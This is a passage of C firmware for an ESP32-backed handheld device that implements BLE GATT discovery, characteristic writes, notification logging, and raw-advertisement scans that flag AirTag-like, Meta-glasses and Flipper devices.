    m1_resp_t resp;

    if (handle == 0) return false;

    memset(&cmd, 0, sizeof(cmd));
    cmd.magic = M1_CMD_MAGIC;
    cmd.cmd_id = CMD_BLE_GATT_SUB;
    cmd.payload[0] = handle & 0xFF;
    cmd.payload[1] = (handle >> 8) & 0xFF;
    cmd.payload[2] = enable ? 1 : 0;
    cmd.payload[3] = mode;
    cmd.payload_len = 4;

    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC) {
        uint8_t rpc_req[3] = {
            (uint8_t)handle, (uint8_t)(handle >> 8), enable ? mode : 0,
        };
        uint8_t rpc_resp;
        uint16_t rlen = 0;
        return m1_esp32_rpc_call(M1_ESP32_RPC_BLE_GATT_SUB,
                                 rpc_req, sizeof(rpc_req),
                                 &rpc_resp, sizeof(rpc_resp), &rlen, 6u) == M1_ESP32_RPC_OK;
    }
    return m1_esp32_send_cmd(&cmd, &resp, BLE_CMD_TIMEOUT_MS + 2000) == 0 &&
        resp.status == RESP_OK;
}

static bool ble_gatt_notify_next(ble_gatt_notify_t *notif)
{
    m1_resp_t resp;

    if (!notif) return false;
    memset(notif, 0, sizeof(*notif));

    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC) {
        uint16_t rlen = 0;
        if (m1_esp32_rpc_call(M1_ESP32_RPC_BLE_GATT_NOTIF, NULL, 0,
                              resp.payload, sizeof(resp.payload), &rlen, 2u) != M1_ESP32_RPC_OK ||
            rlen < 1 || resp.payload[0] == 0)
            return false;
        resp.payload_len = rlen;
    } else if (m1_esp32_simple_cmd(CMD_BLE_GATT_NOTIF, &resp, BLE_NEXT_TIMEOUT_MS) != 0 ||
        resp.status != RESP_OK || resp.payload_len < 1 || resp.payload[0] == 0)
    {
        return false;
    }

    if (resp.payload_len < 5) return false;

    notif->handle = resp.payload[1] | ((uint16_t)resp.payload[2] << 8);
    notif->indication = resp.payload[3];
    notif->value_len = resp.payload[4];
    if (notif->value_len > resp.payload_len - 5) notif->value_len = resp.payload_len - 5;
    if (notif->value_len > sizeof(notif->value)) notif->value_len = sizeof(notif->value);
    memcpy(notif->value, &resp.payload[5], notif->value_len);
    return true;
}

static void ble_gatt_log_notify(const ble_dev_t *dev, const ble_gatt_notify_t *notif)
{
    FIL fil;
    UINT bw;
    char line[170];
    char name[70];
    char hex[111];

    if (!dev || !notif) return;

    f_mkdir(BLE_LOG_DIR);
    if (!ble_append_header_if_new(&fil, BLE_GATT_NOTIFY_FILE,
        "target_addr,target_name,handle,type,value_hex\r\n"))
    {
        return;
    }

    ble_csv_quote_field(name, dev->name[0] ? dev->name : "*no name*", sizeof(name));
    ble_hex_encode(hex, sizeof(hex), notif->value, notif->value_len);
    int len = snprintf(line, sizeof(line), "%s,%s,%04X,%s,%s\r\n",
        dev->addr_str, name, notif->handle,
        notif->indication ? "indicate" : "notify", hex);
    if (len > 0 && len < (int)sizeof(line))
    {
        FRESULT wr = f_write(&fil, line, len, &bw);
        if (wr != FR_OK || bw != (UINT)len)
            M1_LOG_W("BT", "GATT notify log write failed (err=%d)\r\n", wr);
    }
    f_close(&fil);
}

static void ble_gatt_show_detail(const ble_gatt_entry_t *e)
{
    char uuid[24];
    char props[12];
    char ln[26];
    char value_hex[25];

    if (!e) return;
    ble_uuid_to_text(e, uuid, sizeof(uuid));
    ble_gatt_props_text(e->props, props, sizeof(props));
    ble_hex_encode(value_hex, sizeof(value_hex), e->value, e->value_len);

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawXBMP(&m1_u8g2, 0, 0, 128, 14, m1_frame_128_14);
    u8g2_DrawStr(&m1_u8g2, 2, M1_GUI_ROW_SPACING + M1_GUI_FONT_HEIGHT, "GATT Detail");
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    snprintf(ln, sizeof(ln), "H:%04X V:%04X", e->handle1, e->handle2);
    u8g2_DrawStr(&m1_u8g2, 2, 24, ln);
    snprintf(ln, sizeof(ln), "Props:%s Raw:%02X", props, e->props);
    u8g2_DrawStr(&m1_u8g2, 2, 34, ln);
    u8g2_DrawStr(&m1_u8g2, 2, 44, uuid);
    if (e->value_len > 0) u8g2_DrawStr(&m1_u8g2, 2, 54, value_hex);
    u8g2_DrawStr(&m1_u8g2, 2, 63, "[BACK] Exit");
    m1_u8g2_nextpage();

    ble_gatt_wait_back();
}

static uint8_t ble_gatt_write_flags(const ble_gatt_entry_t *e)
{
    if (!e) return 0;
    if ((e->props & BLE_GATT_CHR_F_WRITE) == 0 &&
        (e->props & BLE_GATT_CHR_F_WRITE_NR) != 0)
    {
        return BLE_GATT_WRITE_NO_RSP;
    }
    return 0;
}

static void ble_gatt_write_text_tool(const ble_gatt_entry_t *e)
{
    char text[41] = {0};
    char ln[26];
    bool ok;

    if (!e || m1_vkb_get_text("GATT text:", "", text, sizeof(text) - 1) == 0)
    {
        return;
    }

    ok = ble_gatt_write_value(e->handle2, ble_gatt_write_flags(e),
        (const uint8_t *)text, (uint8_t)strlen(text));
    if (ok) snprintf(ln, sizeof(ln), "Wrote %u bytes", (unsigned)strlen(text));
    else snprintf(ln, sizeof(ln), "Write failed");
    ble_show_pending("GATT Write", ln, NULL);
}

static void ble_gatt_write_hex_tool(const ble_gatt_entry_t *e)
{
    char hex[57] = {0};
    uint8_t data[28];
    uint8_t len;
    char ln[26];
    bool ok;

    if (!e || m1_vkb_get_text("GATT hex:", "", hex, sizeof(hex) - 1) == 0)
    {
        return;
    }

    len = ble_hex_parse(hex, data, sizeof(data));
    if (len == 0)
    {
        ble_show_pending("GATT Write", "No hex bytes", NULL);
        return;
    }

    ok = ble_gatt_write_value(e->handle2, ble_gatt_write_flags(e), data, len);
    if (ok) snprintf(ln, sizeof(ln), "Wrote %u bytes", len);
    else snprintf(ln, sizeof(ln), "Write failed");
    ble_show_pending("GATT Write", ln, NULL);
}

static void ble_gatt_notify_view(const ble_dev_t *dev, const ble_gatt_entry_t *e)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    ble_gatt_notify_t notif;
    uint32_t count = 0;
    char ln[26];
    char hex[25] = "";
    uint16_t last_handle = e ? e->handle2 : 0;
    uint8_t last_len = 0;
    uint8_t mode = (e && (e->props & BLE_GATT_CHR_F_INDICATE)) ? 2 : 1;

    if (!e || !ble_gatt_subscribe_handle(e->handle2, true, mode))
    {
        ble_show_pending("GATT Notify", "Subscribe failed", NULL);
        return;
    }

    while (1)
    {
        while (ble_gatt_notify_next(&notif))
        {
            count++;
            last_handle = notif.handle;
            last_len = notif.value_len;
            ble_hex_encode(hex, sizeof(hex), notif.value,
                notif.value_len > 12 ? 12 : notif.value_len);
            ble_gatt_log_notify(dev, &notif);
        }

        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawXBMP(&m1_u8g2, 0, 0, 128, 14, m1_frame_128_14);
        u8g2_DrawStr(&m1_u8g2, 2, M1_GUI_ROW_SPACING + M1_GUI_FONT_HEIGHT,
            mode == 2 ? "GATT Indicate" : "GATT Notify");
        u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
        snprintf(ln, sizeof(ln), "Count:%lu Len:%u", (unsigned long)count, last_len);
        u8g2_DrawStr(&m1_u8g2, 2, 24, ln);
        snprintf(ln, sizeof(ln), "Handle:%04X", last_handle);
        u8g2_DrawStr(&m1_u8g2, 2, 34, ln);
        if (hex[0]) u8g2_DrawStr(&m1_u8g2, 2, 46, hex);
        else u8g2_DrawStr(&m1_u8g2, 2, 46, "Waiting...");
        u8g2_DrawStr(&m1_u8g2, 2, 63, "[BACK] Stop");
        m1_u8g2_nextpage();

        ret = xQueueReceive(main_q_hdl, &q_item, pdMS_TO_TICKS(500));
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }

    ble_gatt_subscribe_handle(e->handle2, false, mode);
}

static bool ble_gatt_entry_has_tools(const ble_gatt_entry_t *e)
{
    if (!e || e->type != 2) return false;
    return (e->props & (BLE_GATT_CHR_F_WRITE | BLE_GATT_CHR_F_WRITE_NR |
        BLE_GATT_CHR_F_NOTIFY | BLE_GATT_CHR_F_INDICATE)) != 0;
}

static void ble_gatt_tools(const ble_dev_t *dev, const ble_gatt_entry_t *e)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    const char *labels[5];
    uint8_t actions[5];
    uint8_t count = 0;
    uint8_t sel = 0;
    char ln[26];

    if (!e || e->type != 2)
    {
        ble_gatt_show_detail(e);
        return;
    }

    labels[count] = "Detail"; actions[count++] = 0;
    if (e->props & (BLE_GATT_CHR_F_WRITE | BLE_GATT_CHR_F_WRITE_NR))
    {
        labels[count] = "Write Text"; actions[count++] = 1;
        labels[count] = "Write Hex"; actions[count++] = 2;
    }
    if (e->props & (BLE_GATT_CHR_F_NOTIFY | BLE_GATT_CHR_F_INDICATE))
    {
        labels[count] = "Notify View"; actions[count++] = 3;
        labels[count] = "Notify Off"; actions[count++] = 4;
    }

    while (1)
    {
        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawXBMP(&m1_u8g2, 0, 0, 128, 14, m1_frame_128_14);
        u8g2_DrawStr(&m1_u8g2, 2, M1_GUI_ROW_SPACING + M1_GUI_FONT_HEIGHT, "GATT Tools");
        u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
        snprintf(ln, sizeof(ln), "Value:%04X", e->handle2);
        u8g2_DrawStr(&m1_u8g2, 2, 24, ln);
        for (uint8_t i = 0; i < count && i < 3; i++)
        {
            uint8_t idx = (sel + i) % count;
            snprintf(ln, sizeof(ln), "%c%s", i == 0 ? '>' : ' ', labels[idx]);
            u8g2_DrawStr(&m1_u8g2, 2, 36 + i * 9, ln);
        }
        u8g2_DrawStr(&m1_u8g2, 2, 63, "[OK]Run [BACK]");
        m1_u8g2_nextpage();

        ret = xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY);
        if (ret != pdTRUE || q_item.q_evt_type != Q_EVENT_KEYPAD) continue;
        xQueueReceive(button_events_q_hdl, &btn, 0);

        if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            xQueueReset(main_q_hdl);
            break;
        }
        else if (btn.event[BUTTON_UP_KP_ID] == BUTTON_EVENT_CLICK)
        {
            if (sel == 0) sel = count - 1;
            else sel--;
        }
        else if (btn.event[BUTTON_DOWN_KP_ID] == BUTTON_EVENT_CLICK)
        {
            sel++;
            if (sel >= count) sel = 0;
        }
        else if (btn.event[BUTTON_OK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            switch (actions[sel])
            {
            case 0:
                ble_gatt_show_detail(e);
                break;
            case 1:
                ble_gatt_write_text_tool(e);
                break;
            case 2:
                ble_gatt_write_hex_tool(e);
                break;
            case 3:
                ble_gatt_notify_view(dev, e);
                break;
            case 4:
                ble_show_pending("GATT Notify",
                    ble_gatt_subscribe_handle(e->handle2, false,
                        (e->props & BLE_GATT_CHR_F_INDICATE) ? 2 : 1) ?
                        "Notify disabled" : "Disable failed",
                    NULL);
                break;
            default:
                break;
            }
        }
    }
}

static uint16_t ble_gatt_print(bool up_dir)
{
    char ln[26];
    char uuid[24];
    char props[12];

    if (ble_gatt_count == 0) return 0;

    if (up_dir)
    {
        if (ble_gatt_view_idx == 0) ble_gatt_view_idx = ble_gatt_count - 1;
        else ble_gatt_view_idx--;
    }
    else
    {
        ble_gatt_view_idx++;
        if (ble_gatt_view_idx >= ble_gatt_count) ble_gatt_view_idx = 0;
    }

    ble_gatt_entry_t *e = &ble_gatt_list[ble_gatt_view_idx];
    ble_uuid_to_text(e, uuid, sizeof(uuid));
    ble_gatt_props_text(e->props, props, sizeof(props));

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawXBMP(&m1_u8g2, 0, 0, 128, 14, m1_frame_128_14);
    u8g2_DrawStr(&m1_u8g2, 2, M1_GUI_ROW_SPACING + M1_GUI_FONT_HEIGHT, "GATT Discovery");
    snprintf(ln, sizeof(ln), "%d/%d", ble_gatt_view_idx + 1, ble_gatt_count);
    u8g2_DrawStr(&m1_u8g2, 98, M1_GUI_ROW_SPACING + M1_GUI_FONT_HEIGHT, ln);

    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    if (e->type == 1)
    {
        snprintf(ln, sizeof(ln), "SVC %04X-%04X", e->handle1, e->handle2);
        u8g2_DrawStr(&m1_u8g2, 2, 26, ln);
    }
    else if (e->type == 2)
    {
        snprintf(ln, sizeof(ln), "CHR %04X Val:%04X", e->handle1, e->handle2);
        u8g2_DrawStr(&m1_u8g2, 2, 26, ln);
        snprintf(ln, sizeof(ln), "Props:%s %02X", props, e->props);
        u8g2_DrawStr(&m1_u8g2, 2, 36, ln);
    }
    else
    {
        snprintf(ln, sizeof(ln), "DSC %04X Chr:%04X", e->handle1, e->handle2);
        u8g2_DrawStr(&m1_u8g2, 2, 26, ln);
    }

    if (e->value_len > 0)
    {
        char value_hex[25];
        ble_hex_encode(value_hex, sizeof(value_hex), e->value, e->value_len);
        u8g2_DrawStr(&m1_u8g2, 2, 46, value_hex);
    }
    else
    {
        u8g2_DrawStr(&m1_u8g2, 2, 48, uuid);
    }
    if (ble_gatt_entry_has_tools(e)) u8g2_DrawStr(&m1_u8g2, 2, 63, "[OK]Tools [BACK]");
    else u8g2_DrawStr(&m1_u8g2, 2, 63, "[OK]Detail [BACK]");
    m1_u8g2_nextpage();

    return ble_gatt_count;
}

/*============================================================================*/
/**
  * @brief BLE GATT Discovery: scan, pick a device, enumerate services /
  *        characteristics / descriptors, write or subscribe to notifications.
  *
  * Blocking delegate — runs its own button event loop until BACK pops back.
  * The scene wrapper (BtSceneGattDiscovery) handles ESP32 init/deinit and the
  * M1_ESP32_CAP_BLE_GATT capability gate.
  */
/*============================================================================*/
void ble_gatt_discovery(void)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    bool showing_gatt = false;
    uint16_t list_count;

    ble_ensure_esp32_ready();

    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    m1_u8g2_firstpage();
    u8g2_DrawStr(&m1_u8g2, 6, 15, "GATT Discovery");
    u8g2_DrawStr(&m1_u8g2, 6, 30, "Scanning BLE...");
    u8g2_DrawXBMP(&m1_u8g2, M1_LCD_DISPLAY_WIDTH / 2 - 18 / 2,
        M1_LCD_DISPLAY_HEIGHT / 2 - 2, 18, 32, hourglass_18x32);
    m1_u8g2_nextpage();

    list_count = ble_do_scan();
    if (list_count == 0)
    {
        ble_show_pending("GATT Discovery", "No devices found", NULL);
        return;
    }

    ble_view_idx = 1;
    ble_list_print(true);

    while (1)
    {
        if (s_gatt_rpc_pending && ble_gatt_poll_rpc() && ble_gatt_count > 0)
        {
            showing_gatt = true;
            ble_gatt_view_idx = 1;
            ble_gatt_print(true);
        }

        TickType_t wait_ticks = s_gatt_rpc_pending ? pdMS_TO_TICKS(100) : portMAX_DELAY;
        ret = xQueueReceive(main_q_hdl, &q_item, wait_ticks);
        if (ret != pdTRUE || q_item.q_evt_type != Q_EVENT_KEYPAD) continue;

        xQueueReceive(button_events_q_hdl, &btn, 0);
        if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            if (showing_gatt || s_gatt_rpc_pending)
            {
                ble_gatt_disconnect();
            }
            ble_list_free();
            xQueueReset(main_q_hdl);
            break;
        }
        else if (btn.event[BUTTON_UP_KP_ID] == BUTTON_EVENT_CLICK)
        {
            if (showing_gatt) ble_gatt_print(true);
            else ble_list_print(true);
        }
        else if (btn.event[BUTTON_DOWN_KP_ID] == BUTTON_EVENT_CLICK)
        {
            if (showing_gatt) ble_gatt_print(false);
            else ble_list_print(false);
        }
        else if (!showing_gatt && !s_gatt_rpc_pending &&
                 btn.event[BUTTON_OK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            if (ble_gatt_fetch(&ble_list[ble_view_idx]) > 0)
            {
                showing_gatt = true;
                ble_gatt_view_idx = 1;
                ble_gatt_print(true);
            }
        }
        else if (showing_gatt && btn.event[BUTTON_OK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            ble_gatt_tools(&ble_list[ble_view_idx], &ble_gatt_list[ble_gatt_view_idx]);
            if (ble_gatt_count > 0)
            {
                ble_gatt_view_idx++;
                if (ble_gatt_view_idx >= ble_gatt_count) ble_gatt_view_idx = 0;
            }
            ble_gatt_print(true);
        }
    }
}


typedef enum {
    BLE_RAW_ANALYZER = 0,
    BLE_RAW_AIRTAG,
    BLE_RAW_FLIPPER,
    BLE_RAW_META,
} ble_raw_mode_t;

static bool ble_adv_next_field(const uint8_t *adv, uint8_t adv_len, uint8_t *idx,
    uint8_t *type, const uint8_t **data, uint8_t *data_len)
{
    while (*idx < adv_len)
    {
        uint8_t field_len = adv[*idx];
        (*idx)++;

        if (field_len == 0) continue;
        if (*idx + field_len > adv_len) return false;

        *type = adv[*idx];
        *data = &adv[*idx + 1];
        *data_len = field_len - 1;
        *idx += field_len;
        return true;
    }

    return false;
}

static char ble_ascii_lower(char c)
{
    if (c >= 'A' && c <= 'Z') return c + ('a' - 'A');
    return c;
}

static bool ble_bytes_contains_text(const uint8_t *data, uint8_t data_len, const char *needle)
{
    uint8_t needle_len = (uint8_t)strlen(needle);

    if (!needle_len || data_len < needle_len) return false;

    for (uint8_t i = 0; i <= data_len - needle_len; i++)
    {
        bool match = true;
        for (uint8_t j = 0; j < needle_len; j++)
        {
            if (ble_ascii_lower((char)data[i + j]) != ble_ascii_lower(needle[j]))
            {
                match = false;
                break;
            }
        }
        if (match) return true;
    }

    return false;
}

static bool ble_adv_name_contains(const uint8_t *adv, uint8_t adv_len, const char *needle)
{
    uint8_t idx = 0;
    uint8_t type;
    const uint8_t *data;
    uint8_t data_len;

    while (ble_adv_next_field(adv, adv_len, &idx, &type, &data, &data_len))
    {
        if ((type == 0x08 || type == 0x09) &&
            ble_bytes_contains_text(data, data_len, needle))
        {
            return true;
        }
    }

    return false;
}

static bool ble_adv_get_name(const uint8_t *adv, uint8_t adv_len, char *name, uint8_t name_len)
{
    uint8_t idx = 0;
    uint8_t type;
    const uint8_t *data;
    uint8_t data_len;

    if (!name || name_len == 0) return false;
    name[0] = '\0';

    while (ble_adv_next_field(adv, adv_len, &idx, &type, &data, &data_len))
    {
        if (type == 0x08 || type == 0x09)
        {
            if (data_len >= name_len) data_len = name_len - 1;
            memcpy(name, data, data_len);
            name[data_len] = '\0';
            return true;
        }
    }

    return false;
}

typedef struct {
    uint16_t total;
    uint16_t matches;
    uint16_t apple_count;
    uint16_t flipper_count;
    uint16_t named_count;
    char first_addr[18];
    char first_name[20];
    int8_t first_rssi;
} ble_raw_scan_result_t;

static void ble_wait_back(void)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;

    while (xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY) == pdTRUE) {
        if (q_item.q_evt_type != Q_EVENT_KEYPAD) continue;
        if (xQueueReceive(button_events_q_hdl, &btn, 0) == pdTRUE &&
            btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK) {
            xQueueReset(main_q_hdl);
            break;
        }
    }
}

static ble_detector_scan_route_t ble_detector_current_route(bool prefer_raw,
                                                             bool require_raw)
{
    esp32_transport_t transport = m1_esp32_active_transport();
    bool raw_supported = transport == ESP32_TRANSPORT_BINARY_SPI ||
                         (transport == ESP32_TRANSPORT_RPC &&
                          m1_esp32_has_cap(M1_ESP32_CAP_BLE_RAW));
    bool names_supported = transport == ESP32_TRANSPORT_BINARY_SPI ||
                           transport == ESP32_TRANSPORT_RPC;

    return ble_detector_select_scan_route(raw_supported, names_supported,
                                          prefer_raw, require_raw);
}

static bool ble_raw_scan_collect(ble_raw_mode_t mode,
                                 ble_raw_scan_result_t *scan,
                                 const volatile bool *cancel_requested)
{
    m1_resp_t resp;
    uint16_t expected;
    int ret;
    char name[30];
    bool use_rpc = m1_esp32_active_transport() == ESP32_TRANSPORT_RPC;

    if (!scan) return false;
    memset(scan, 0, sizeof(*scan));
    if (use_rpc) {
        if (!m1_esp32_has_cap(M1_ESP32_CAP_BLE_RAW) ||
            m1_esp32_rpc_ble_raw_scan_start(5u) != M1_ESP32_RPC_OK)
            return false;
        expected = BLE_DEV_MAX;
    } else {
        ret = m1_esp32_simple_cmd(CMD_BLE_SCAN_START, &resp, BLE_SCAN_TIMEOUT_MS);
        if (ret != 0 || resp.status != RESP_OK || resp.payload_len < 2u)
            return false;
        expected = (uint16_t)resp.payload[0] |
                   ((uint16_t)resp.payload[1] << 8u);
        if (expected > BLE_DEV_MAX) expected = BLE_DEV_MAX;
    }
    if (ble_scan_cancelled(cancel_requested))
        return false;

    uint32_t scan_started = HAL_GetTick();
    for (uint16_t i = 0u; i < expected; i++) {
        if (ble_scan_cancelled(cancel_requested))
            return false;

        uint8_t adv_len;
        const uint8_t *adv;
        const uint8_t *adv_addr;
        int8_t adv_rssi;
        m1_esp32_rpc_ble_raw_adv_t raw;
        if (use_rpc) {
            bool done = false;
            m1_esp32_rpc_status_t scan_status =
                m1_esp32_rpc_ble_raw_scan_next(&raw, &done);
            if (scan_status == M1_ESP32_RPC_PENDING) {
                if (HAL_GetTick() - scan_started > 7000u)
                    break;
                i--;
                vTaskDelay(pdMS_TO_TICKS(100));
                continue;
            }
            if (scan_status != M1_ESP32_RPC_OK || done)
                break;
            adv_len = raw.adv_len;
            adv = raw.adv;
            adv_addr = raw.addr;
            adv_rssi = raw.rssi;
        } else {
            ret = m1_esp32_simple_cmd(CMD_BLE_SCAN_NEXT_RAW, &resp,
                                      BLE_NEXT_TIMEOUT_MS);
            if (ret != 0 || resp.status != RESP_OK || resp.payload_len < 9u)
                break;
            adv_len = resp.payload[8];
            if (adv_len > resp.payload_len - 9u)
                adv_len = (uint8_t)(resp.payload_len - 9u);
            adv = &resp.payload[9];
            adv_addr = &resp.payload[2];
            adv_rssi = (int8_t)resp.payload[0];
        }
        if (ble_scan_cancelled(cancel_requested))
            return false;

        bool has_name = ble_adv_get_name(adv, adv_len, name, sizeof(name));
        bool is_airtag = ble_detector_advertisement_matches(
            adv, adv_len, BLE_DETECTOR_AIRTAG);
        bool is_meta = ble_detector_advertisement_matches(
            adv, adv_len, BLE_DETECTOR_RAY_BAN_META_ADV);
        bool is_flipper = ble_adv_name_contains(adv, adv_len, "flipper");
        bool is_match = mode == BLE_RAW_ANALYZER ||
                        (mode == BLE_RAW_AIRTAG && is_airtag) ||
                        (mode == BLE_RAW_FLIPPER && is_flipper) ||
                        (mode == BLE_RAW_META && is_meta);

        scan->total++;
        if (has_name) scan->named_count++;
        if (is_airtag) scan->apple_count++;
        if (is_flipper) scan->flipper_count++;
        if (!is_match) continue;

        scan->matches++;
        if (scan->first_addr[0] == '\0') {
            snprintf(scan->first_addr, sizeof(scan->first_addr),
                     "%02X:%02X:%02X:%02X:%02X:%02X",
                     adv_addr[0], adv_addr[1], adv_addr[2],
                     adv_addr[3], adv_addr[4], adv_addr[5]);
            scan->first_rssi = adv_rssi;
            if (has_name) {
                strncpy(scan->first_name, name, sizeof(scan->first_name) - 1u);
                scan->first_name[sizeof(scan->first_name) - 1u] = '\0';
            }
        }
    }
    return true;
}

static void ble_raw_detection_draw(const char *title,
                                   const char *kind,
                                   const ble_raw_scan_result_t *scan)
{
    char line[26];

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, title);
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    snprintf(line, sizeof(line), "Candidates:%u",
             (unsigned)scan->matches);
    u8g2_DrawStr(&m1_u8g2, 2, 23, line);
    u8g2_DrawStr(&m1_u8g2, 2, 31, kind);
    if (scan->matches > 0u) {
        u8g2_DrawStr(&m1_u8g2, 2, 40, scan->first_addr);
        snprintf(line, sizeof(line), "RSSI:%d dBm", scan->first_rssi);
        u8g2_DrawStr(&m1_u8g2, 2, 50, line);
    } else {
        u8g2_DrawStr(&m1_u8g2, 2, 43, "No signature this scan");
    }
    u8g2_DrawStr(&m1_u8g2, 2, 62, "Heuristic only - BACK");
    m1_u8g2_nextpage();
}

static void ble_raw_scan_report(const char *title, ble_raw_mode_t mode)
{
    ble_raw_scan_result_t scan;
    char ln[26];

    ble_ensure_esp32_ready();
    if (ble_detector_current_route(true, true) != BLE_DETECTOR_ROUTE_RAW) {
        ble_show_pending(title, "Raw ads unavailable", "Requires binary SPI");
        return;
    }

    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    m1_u8g2_firstpage();
    u8g2_DrawStr(&m1_u8g2, 6, 15, title);
    u8g2_DrawStr(&m1_u8g2, 6, 30, "Scanning raw adv...");
    u8g2_DrawXBMP(&m1_u8g2, M1_LCD_DISPLAY_WIDTH / 2 - 18 / 2,
        M1_LCD_DISPLAY_HEIGHT / 2 - 2, 18, 32, hourglass_18x32);
    m1_u8g2_nextpage();

    if (!ble_raw_scan_collect(mode, &scan, NULL)) {
        ble_show_pending(title, "Scan failed", "Check ESP32 FW");
        return;
    }

    if (mode != BLE_RAW_ANALYZER) {
        ble_raw_detection_draw(
            title,
            mode == BLE_RAW_AIRTAG ? "AirTag-like BLE ad" :
            mode == BLE_RAW_META ? "Meta UUID signature" : "Flipper name",
            &scan);
        ble_wait_back();
        return;
    }

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, title);
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    uint8_t y = 22;
    snprintf(ln, sizeof(ln), "Total:%u Match:%u",
             (unsigned)scan.total, (unsigned)scan.matches);
    u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

    if (mode == BLE_RAW_ANALYZER) {
        snprintf(ln, sizeof(ln), "Name:%u Apple:%u",
                 (unsigned)scan.named_count, (unsigned)scan.apple_count);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;
        snprintf(ln, sizeof(ln), "Flipper:%u", (unsigned)scan.flipper_count);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln);
    }
    m1_u8g2_nextpage();
    ble_wait_back();
}

static void ble_name_detector_draw(const char *title, const char *confidence)
{
    char line[28];
    const ble_dev_t *device = &ble_list[ble_view_idx];

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, title);
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    snprintf(line, sizeof(line), "Possible matches:%u",
             (unsigned)ble_count);
    u8g2_DrawStr(&m1_u8g2, 2, 22, line);
    u8g2_DrawStr(&m1_u8g2, 2, 32, device->name[0] ? device->name : "(no name)");
    u8g2_DrawStr(&m1_u8g2, 2, 42, device->addr_str);
    snprintf(line, sizeof(line), "RSSI:%d dBm", device->rssi);
    u8g2_DrawStr(&m1_u8g2, 2, 51, line);
    u8g2_DrawStr(&m1_u8g2, 2, 60, confidence);
    m1_u8g2_nextpage();
}

static void ble_name_detector_run(const char *title,
                                  ble_detector_name_kind_t kind,
                                  const char *confidence)
{
    S_M1_Buttons_Status button_status;
    S_M1_Main_Q_t q_item;

    ble_ensure_esp32_ready();
    if (ble_detector_current_route(false, false) !=
        BLE_DETECTOR_ROUTE_NAMES) {
        ble_show_pending(title, "BLE scan unavailable", NULL);
        return;
    }
    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 6, 15, title);
    u8g2_DrawStr(&m1_u8g2, 6, 30, "Scanning BLE names...");
    m1_u8g2_nextpage();

    if (ble_do_scan() == 0u) {
        ble_list_free();
        ble_show_pending(title, "No BLE devices found", NULL);
        return;
    }

    uint16_t found = 0u;
    for (uint16_t i = 0u; i < ble_count; i++) {
        if (!ble_detector_name_matches(ble_list[i].name, kind)) continue;
        if (found != i) ble_list[found] = ble_list[i];
        found++;
    }
    ble_count = found;
    if (ble_count == 0u) {
        ble_list_free();
        ble_show_pending(title, "No candidates found", "Name match only");
        return;
    }

    ble_view_idx = 0u;
    ble_name_detector_draw(title, confidence);
    while (1) {
        if (xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY) != pdTRUE ||
            q_item.q_evt_type != Q_EVENT_KEYPAD ||
            xQueueReceive(button_events_q_hdl, &button_status, 0) != pdTRUE)
            continue;

        if (button_status.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK) {
            ble_list_free();
            xQueueReset(main_q_hdl);
            return;
        }
        if (button_status.event[BUTTON_UP_KP_ID] == BUTTON_EVENT_CLICK) {
